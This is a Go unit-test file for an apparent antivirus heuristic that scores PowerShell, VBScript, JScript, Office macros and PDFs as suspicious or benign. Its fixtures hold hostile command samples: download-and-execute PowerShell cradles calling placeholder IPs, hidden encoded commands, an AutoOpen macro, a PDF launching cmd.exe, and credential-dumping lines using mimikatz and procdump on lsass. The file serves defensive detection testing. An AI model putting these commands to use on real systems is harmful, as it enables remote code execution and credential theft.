package main

import (
	"bytes"
	"strings"
	"testing"
)

// utf16leBytes encodes ASCII text the way Office stores it in some legacy
// documents, without a BOM so the detection heuristic is exercised.
func utf16leBytes(text string) []byte {
	out := make([]byte, 0, len(text)*2)
	for _, r := range text {
		out = append(out, byte(r&0xff), byte(r>>8))
	}
	return out
}

func TestAVContentBenignPowerShell(t *testing.T) {
	script := `# Cleanup helper
$ErrorActionPreference = "Stop"
Get-ChildItem -Path $env:TEMP -Filter *.tmp | Remove-Item -Force
Write-Host "done"
`
	kind, name, score, reasons := analyzeAVContent(`C:\Scripts\cleanup.ps1`, []byte(script))
	if kind != "" || name != "" || score != 0 || len(reasons) != 0 {
		t.Fatalf("benign PowerShell = %q/%q/%d/%v, want no finding", kind, name, score, reasons)
	}
}

func TestAVContentMaliciousPowerShell(t *testing.T) {
	script := `# bootstrap
powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA
IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a.ps1')
`
	kind, name, score, reasons := analyzeAVContent(`C:\Users\Public\update.ps1`, []byte(script))
	if kind != "script" {
		t.Fatalf("kind = %q, want script", kind)
	}
	if score < 60 {
		t.Fatalf("score = %d, want >= 60 (reasons %v)", score, reasons)
	}
	if len(reasons) < 2 {
		t.Fatalf("reasons = %v, want at least 2", reasons)
	}
	if name != "Suspicious PowerShell" {
		t.Fatalf("name = %q, want Suspicious PowerShell", name)
	}
}

func TestAVContentSingleIndicatorDoesNotFlag(t *testing.T) {
	// "IEX" alone is common in legitimately written scripts; one indicator must
	// never be enough, and a repeated token must not accumulate score.
	cases := map[string]string{
		"one token":       `$cmd = "IEX"`,
		"repeated token":  `IEX; IEX; IEX; IEX; IEX`,
		"two weak tokens": `$ErrorActionPreference = "SilentlyContinue"` + "\n" + `-nop`,
		"download only":   `$c = New-Object Net.WebClient`,
	}
	for label, body := range cases {
		kind, name, score, reasons := analyzeAVContent(`C:\Scripts\partial.ps1`, []byte(body))
		if kind != "" || name != "" || score != 0 || len(reasons) != 0 {
			t.Fatalf("%s = %q/%q/%d/%v, want no finding", label, kind, name, score, reasons)
		}
	}
}

func TestAVContentVBScript(t *testing.T) {
	script := `' ActiveXObject helper
Set sh = CreateObject("WScript.Shell")
sh.Run "powershell -EncodedCommand SQBFAFgA", 0, False
Set http = CreateObject("MSXML2.XMLHTTP")
`
	kind, _, score, reasons := analyzeAVContent(`C:\Users\chase\Desktop\run.vbs`, []byte(script))
	if kind != "script" {
		t.Fatalf("kind = %q, want script", kind)
	}
	if score < 60 || len(reasons) < 2 {
		t.Fatalf("vbs = %d/%v, want score >= 60 with 2+ reasons", score, reasons)
	}
}

func TestAVContentIgnoresNonScriptExtensions(t *testing.T) {
	body := `IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/x')`
	for _, path := range []string{`C:\notes.txt`, `C:\Windows\System32\cmd.exe`, `C:\readme`} {
		kind, name, score, reasons := analyzeAVContent(path, []byte(body))
		if kind != "" || name != "" || score != 0 || len(reasons) != 0 {
			t.Fatalf("%s = %q/%q/%d/%v, want no finding", path, kind, name, score, reasons)
		}
	}
	if kind, _, score, _ := analyzeAVContent(`C:\empty.ps1`, nil); kind != "" || score != 0 {
		t.Fatalf("nil data = %q/%d, want no finding", kind, score)
	}
}

func TestAVContentMacroUTF16(t *testing.T) {
	macro := `Attribute VB_Name = "Module1"
Sub AutoOpen()
    Shell "powershell -nop -w hidden", 0
    Set obj = CreateObject("WScript.Shell")
End Sub
`
	kind, name, score, reasons := analyzeAVContent(`C:\Docs\invoice.docm`, utf16leBytes(macro))
	if kind != "macro" {
		t.Fatalf("kind = %q, want macro", kind)
	}
	if score < 60 || len(reasons) < 2 {
		t.Fatalf("macro = %d/%v, want score >= 60 with 2+ reasons", score, reasons)
	}
	if name != "Suspicious Office macro" {
		t.Fatalf("name = %q, want Suspicious Office macro", name)
	}

	// The same bytes with a UTF-16LE BOM must decode identically.
	bom := append([]byte{0xFF, 0xFE}, utf16leBytes(macro)...)
	if k, _, s, _ := analyzeAVContent(`C:\Docs\invoice.docm`, bom); k != "macro" || s < 60 {
		t.Fatalf("bom macro = %q/%d, want macro with score >= 60", k, s)
	}

	benign := []byte(`Quarterly summary: revenue grew 12 percent. See the appendix for details.`)
	if k, n, s, r := analyzeAVContent(`C:\Docs\report.docm`, benign); k != "" || n != "" || s != 0 || len(r) != 0 {
		t.Fatalf("benign document = %q/%q/%d/%v, want no finding", k, n, s, r)
	}
}

func TestAVContentObfuscatedJScript(t *testing.T) {
	blob := strings.Repeat("QUJD", 40) // 160 base64 characters
	script := `var payload = "` + blob + `";
var decoded = eval(unescape(payload));
var obj = new ActiveXObject("WScript.Shell");
`
	kind, name, score, reasons := analyzeAVContent(`C:\Users\Public\loader.js`, []byte(script))
	if kind != "script" {
		t.Fatalf("kind = %q, want script", kind)
	}
	if score < 60 || len(reasons) < 2 {
		t.Fatalf("js = %d/%v, want score >= 60 with 2+ reasons", score, reasons)
	}
	if name != "Suspicious script" {
		t.Fatalf("name = %q, want Suspicious script", name)
	}
}

func TestAVContentWindowIsCapped(t *testing.T) {
	tail := []byte("\npowershell -enc SQBFAFgA\nIEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a')\n")
	filler := bytes.Repeat([]byte("a"), avContentWindow)

	if kind, _, score, reasons := analyzeAVContent(`C:\big.ps1`, append(append([]byte{}, filler...), tail...)); kind != "" || score != 0 {
		t.Fatalf("tail past window = %q/%d/%v, want no finding", kind, score, reasons)
	}
	if kind, _, score, _ := analyzeAVContent(`C:\big.ps1`, append(append([]byte{}, tail...), filler...)); kind != "script" || score < 60 {
		t.Fatalf("tail inside window = %q/%d, want script with score >= 60", kind, score)
	}
}

func TestAVContentMasksEmbeddedBase64(t *testing.T) {
	// Emscripten/Wasm loaders embed a large base64 blob. Random bytes in that
	// blob can spell short keywords such as "pwsh" by chance, so keyword
	// matching must run on the masked text, not the payload.
	blob := strings.Repeat("pwsh", 40)
	script := `var wasm = base64Decode("` + blob + `");
var req = new XMLHttpRequest();
req.open("GET", "tool.wasm");
req.exec("load");
`
	kind, name, score, reasons := analyzeAVContent(`C:\Tools\loader.js`, []byte(script))
	if kind != "" || name != "" || score != 0 || len(reasons) != 0 {
		t.Fatalf("benign loader = %q/%q/%d/%v, want no finding", kind, name, score, reasons)
	}
	masked := avMaskBase64Blobs(script)
	if strings.Contains(masked, "pwsh") {
		t.Fatal("base64 blob was not masked")
	}
	if !strings.Contains(strings.ToLower(masked), "xmlhttprequest") {
		t.Fatal("masking removed ordinary code")
	}
}

func TestAVContentPDFJavaScriptAndLaunch(t *testing.T) {
	pdf := []byte(`%PDF-1.7
1 0 obj << /Type /Catalog /OpenAction 4 0 R >> endobj
4 0 obj << /S /JavaScript /JS (app.alert('x');) >> endobj
5 0 obj << /S /Launch /F (cmd.exe) >> endobj
6 0 obj << /Type /EmbeddedFile /Length 3 >> stream
abc
endstream endobj
%%EOF`)
	kind, name, score, reasons := analyzeAVContent(`C:\Users\Public\invoice.pdf`, pdf)
	if kind != "pdf" {
		t.Fatalf("kind = %q, want pdf", kind)
	}
	if score < 60 || len(reasons) < 2 {
		t.Fatalf("pdf = %d/%v, want score >= 60 with 2+ reasons", score, reasons)
	}
	if name != "Suspicious PDF" {
		t.Fatalf("name = %q, want Suspicious PDF", name)
	}
}

func TestAVContentBenignPDF(t *testing.T) {
	pdf := []byte(`%PDF-1.7
1 0 obj << /Type /Catalog /Pages 2 0 R /PageMode /UseNone >> endobj
2 0 obj << /Type /Pages /Kids [3 0 R] /Count 1 >> endobj
3 0 obj << /Type /Page /Parent 2 0 R /Contents 4 0 R >> endobj
4 0 obj << /Length 18 >> stream
BT (Hello) Tj ET
endstream endobj
trailer << /Root 1 0 R >>
%%EOF`)
	if kind, name, score, reasons := analyzeAVContent(`C:\Docs\report.pdf`, pdf); kind != "" || name != "" || score != 0 || len(reasons) != 0 {
		t.Fatalf("benign pdf = %q/%q/%d/%v, want no finding", kind, name, score, reasons)
	}
}

func TestAVContentScoreIsCapped(t *testing.T) {
	script := `mimikatz sekurlsa::logonpasswords
[Reflection.Assembly]::Load(amsiutils)
procdump -ma lsass.exe
powershell -encodedcommand SQBFAFgA
IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.7/a')
schtasks /create /tn x /tr y
certutil -decode a.b64 a.exe
`
	kind, _, score, _ := analyzeAVContent(`C:\Users\Public\stage.ps1`, []byte(script))
	if kind != "script" {
		t.Fatalf("kind = %q, want script", kind)
	}
	if score != 100 {
		t.Fatalf("score = %d, want cap at 100", score)
	}
}
